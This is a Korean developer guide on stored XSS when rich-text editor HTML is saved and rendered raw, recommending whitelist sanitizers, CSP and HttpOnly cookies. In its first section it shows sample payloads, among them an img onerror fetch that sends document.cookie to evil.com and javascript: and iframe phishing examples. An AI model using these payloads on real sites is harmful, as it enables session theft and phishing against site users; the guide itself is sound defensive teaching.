---
layout: default
title: 에디터 HTML 저장과 XSS
description: 스마트에디터처럼 HTML을 DB에 그대로 저장하고 렌더링할 때의 XSS 위험과 화이트리스트 Sanitizer 해결법
---

# 에디터 HTML 저장과 XSS

> **질문**: 스마트에디터처럼 이미지 때문에 HTML이 그대로 DB에 저장되고, 가져올 때 태그가 그대로 실행되는데 괜찮은가?
>
> **답**: **그대로라면 안전하지 않다.** 대표적인 Stored XSS 경로다.
> 다만 escape할 수도 없으니, **허용한 태그·속성만 남기는 화이트리스트 정제(Sanitize)** 를 해야 한다.

---

## 1. 왜 문제인가

### 일반 게시판 vs 에디터 게시판

| 구분 | 저장되는 값 | 출력 방식 | XSS 대응 |
| --- | --- | --- | --- |
| 일반 텍스트 | `안녕하세요` | escape 해서 출력 (`c:out`) | escape로 해결 |
| 에디터 (HTML) | `<p><b>안녕</b><img src="/upload/a.png"></p>` | **HTML 그대로 출력** | escape하면 서식이 깨짐 → **다른 방법 필요** |

에디터 내용은 `<b>`, `<img>`, `<table>` 같은 태그가 **실제로 동작해야** 하므로 `c:out`을 쓸 수 없다.
그래서 보통 `${board.content}`처럼 그대로 출력하게 되는데, 이 순간 XSS에 열린다.

### 에디터 화면은 방어가 아니다

"에디터에서 입력하면 에디터가 알아서 막아주지 않나?" → **아니다.**

- 에디터는 **브라우저(클라이언트)** 에서 동작하는 JS일 뿐이다.
- 공격자는 에디터를 거치지 않고, 개발자 도구나 Burp Suite, Postman으로 **저장 요청을 직접 조작**할 수 있다.

```
POST /board/save
content=<p>공지사항</p><img src=x onerror="fetch('https://evil.com/?c='+document.cookie)">
```

→ 서버가 그대로 DB에 저장하고 그대로 출력하면, **이 글을 여는 모든 사람**(관리자 포함)의 브라우저에서 스크립트가 실행된다.

### 이미지 태그 자체가 공격 수단이 되기도 한다

```html
<img src="x" onerror="alert(1)">           <!-- 이벤트 핸들러 -->
<img src="javascript:alert(1)">            <!-- 구형 브라우저 -->
<a href="javascript:alert(1)">링크</a>      <!-- 링크 -->
<iframe src="https://evil.com/phishing">   <!-- 피싱 화면 삽입 -->
<div style="position:fixed;top:0;left:0;width:100%;height:100%">가짜 로그인 폼</div>
```

`<img>`를 허용한다고 해서 `<img>`의 **모든 속성**을 허용하면 안 된다.

---

## 2. 해결 방향: 블랙리스트가 아니라 화이트리스트

| 방식 | 내용 | 평가 |
| --- | --- | --- |
| 블랙리스트 | `<script>`, `onerror` 등 **위험한 것을 찾아서 제거** | ❌ 우회 방법이 끝없이 나옴 |
| 화이트리스트 | `<p>`, `<b>`, `<img src alt>` 등 **허용한 것만 남기고 나머지 전부 제거** | ✅ 권장 |

### 화이트리스트 예시

| 허용 태그 | 허용 속성 |
| --- | --- |
| `p`, `br`, `b`, `strong`, `i`, `u`, `span`, `div` | `style` (제한적) |
| `h1` ~ `h6`, `ul`, `ol`, `li`, `blockquote` | – |
| `table`, `tr`, `td`, `th` | `colspan`, `rowspan` |
| `a` | `href` (`http`, `https`만) |
| `img` | `src` (`http`, `https` 또는 **자기 서버 업로드 경로만**), `alt`, `width`, `height` |

**항상 제거할 것**

- `script`, `iframe`, `object`, `embed`, `form`, `input`
- 모든 `on*` 이벤트 속성 (`onerror`, `onload`, `onclick` …)
- `javascript:`, `data:` 등 위험한 URL 스킴

---

## 3. 구현 방법 (Java / Spring)

### 3-1. OWASP Java HTML Sanitizer

```xml
<dependency>
    <groupId>com.googlecode.owasp-java-html-sanitizer</groupId>
    <artifactId>owasp-java-html-sanitizer</artifactId>
    <version>{최신 버전}</version>
</dependency>
```

```java
import org.owasp.html.PolicyFactory;
import org.owasp.html.Sanitizers;

public class HtmlSanitizer {

    // 기본 제공 정책 조합
    private static final PolicyFactory POLICY = Sanitizers.FORMATTING  // b, i, u 등
            .and(Sanitizers.BLOCKS)      // p, div, h1~h6, ul, li 등
            .and(Sanitizers.LINKS)       // a href (안전한 URL만)
            .and(Sanitizers.IMAGES)      // img
            .and(Sanitizers.TABLES)      // table
            .and(Sanitizers.STYLES);     // 안전한 style 속성만

    public static String sanitize(String html) {
        return POLICY.sanitize(html);
    }
}
```

직접 정책을 세밀하게 정할 수도 있다.

```java
import org.owasp.html.HtmlPolicyBuilder;

PolicyFactory policy = new HtmlPolicyBuilder()
        .allowElements("p", "br", "b", "strong", "i", "u", "ul", "ol", "li", "img", "a")
        .allowUrlProtocols("http", "https")
        .allowAttributes("href").onElements("a")
        .allowAttributes("src", "alt", "width", "height").onElements("img")
        .requireRelNofollowOnLinks()
        .toFactory();
```

### 3-2. jsoup

```java
import org.jsoup.Jsoup;
import org.jsoup.safety.Safelist;

String safe = Jsoup.clean(html, Safelist.relaxed());
```

- `Safelist.basic()`, `Safelist.relaxed()` 등 기본 정책 제공 (`relaxed`는 `img`, `table` 등 포함)
- HTML 파싱·조작 기능도 있어서, 정제와 함께 **img 경로 보정** 같은 작업을 하기 편함

### 3-3. Lucy XSS Filter (네이버)

이름이 비슷해서 헷갈리지만 **두 가지가 다르다.**

| 라이브러리 | 방식 | 에디터에 적합? |
| --- | --- | --- |
| `lucy-xss-servlet-filter` | 요청 파라미터를 **escape** (`<` → `&lt;`) | ❌ 에디터 HTML까지 escape되어 깨짐 → 에디터 파라미터는 보통 예외 처리함 |
| `lucy-xss-filter` (XssFilter / XssSaxFilter) | 설정 파일 기반 **화이트리스트 정제** | ✅ 에디터용 |

> 서블릿 필터를 쓰는 환경에서는 **에디터 파라미터를 필터 예외로 빼는 경우가 많다.**
> 이때 그 파라미터는 **아무 방어도 없는 상태**가 되기 쉬우므로, 반드시 별도 Sanitizer를 적용해야 한다.

### 3-4. 어디서 정제할까: 저장할 때 vs 출력할 때

| 시점 | 장점 | 단점 |
| --- | --- | --- |
| **저장할 때** | DB에 깨끗한 값만 남음. 출력 쪽 실수가 있어도 안전 | 정책을 바꿔도 이미 저장된 데이터에는 적용 안 됨 |
| **출력할 때** | 정책 변경이 과거 데이터에도 바로 적용 | 출력하는 곳이 여러 곳이면 빠뜨리기 쉬움. 매번 처리 비용 |

**권장**: **저장할 때 서버(Service/Controller)에서 반드시 정제**하고,
기존 데이터가 이미 쌓여 있는 레거시라면 **출력할 때도 한 번 더** 정제한다.

```java
@PostMapping("/board/save")
public String save(BoardForm form) {
    form.setContent(HtmlSanitizer.sanitize(form.getContent()));  // 서버에서 정제
    boardService.save(form);
    return "redirect:/board/list";   // PRG
}
```

### 3-5. 프론트 정제(DOMPurify)는 보조 수단

```javascript
el.innerHTML = DOMPurify.sanitize(html);
```

- 브라우저에서 렌더링하기 직전에 정제 → DOM-based XSS 방어에 유용
- 하지만 **서버 저장 단계의 정제를 대신할 수 없다** (요청 조작으로 우회 가능)

---

## 4. 이미지 관련 추가 체크

에디터가 HTML을 저장하는 가장 흔한 이유가 이미지이므로, 이미지 쪽도 같이 봐야 한다.

### img `src`는 자기 서버 경로만 허용

- 외부 URL 이미지를 허용하면
  - 외부 서버가 **글을 연 사용자의 IP·접속 시간**을 수집할 수 있음 (트래킹)
  - 나중에 그 URL의 이미지를 다른 내용으로 바꿔치기할 수 있음
- 가능하면 **업로드 경로(`/upload/...`)로 시작하는 src만 허용**

### 업로드 파일 자체 검증

- 확장자만 보지 말고 **실제 파일 내용(MIME 타입)** 확인 (Apache Tika 등)
- **SVG 주의**: SVG는 XML이라 안에 `<script>`를 넣을 수 있음 → 업로드 허용 목록에서 빼거나 별도 정제
- 업로드 파일은 **웹 루트 밖**에 저장하고, 다운로드 컨트롤러를 통해 제공
- 응답 헤더 `X-Content-Type-Options: nosniff` 설정 → 브라우저가 파일 내용을 멋대로 추측해서 실행하지 않게

### 이미지 경로는 환경에 독립적으로 저장

- `http://내부서버:8080/app/upload/a.png`처럼 **도메인·contextPath를 포함한 절대 경로로 저장**하면
  접속 경로(내부망/외부망)나 contextPath가 바뀔 때 이미지가 깨진다.
- 경로는 상대 경로나 **파일 ID**로 저장하고, 출력할 때 현재 환경에 맞게 붙이는 게 좋다.

---

## 5. 추가 방어선

| 방어 | 효과 |
| --- | --- |
| 세션 쿠키 `HttpOnly` | 스크립트가 실행돼도 세션 쿠키는 못 읽음 |
| CSP 헤더 | 인라인 스크립트·이벤트 핸들러 실행 차단 → Sanitizer가 놓쳐도 실행 안 됨 |
| 관리자 화면 분리 | 관리자가 XSS 글을 열면 피해가 가장 큼 → 관리자 페이지에서 게시글 미리보기 시 특히 주의 |

---

## 6. 정리

```
[에디터] ──(HTML)──▶ [서버: 화이트리스트 Sanitize] ──▶ [DB: 정제된 HTML]
                                                          │
[브라우저] ◀──(그대로 출력 + CSP + HttpOnly)───────────────┘
```

- 에디터 HTML을 **그대로 저장하고 그대로 출력하면 Stored XSS 위험이 있다.**
- 에디터(클라이언트)는 방어 수단이 아니다. **서버에서 정제해야 한다.**
- 정제는 **블랙리스트가 아니라 화이트리스트**로 한다. (OWASP Java HTML Sanitizer, jsoup, lucy-xss-filter)
- 서블릿 필터에서 에디터 파라미터를 예외 처리했다면, 그 파라미터는 **반드시 따로 정제**한다.
- 이미지는 `src` 허용 범위, 업로드 파일 검증(SVG), 경로 저장 방식까지 같이 확인한다.

👉 XSS 기본 개념은 [XSS 정리](XSS%20정리.html) 참고
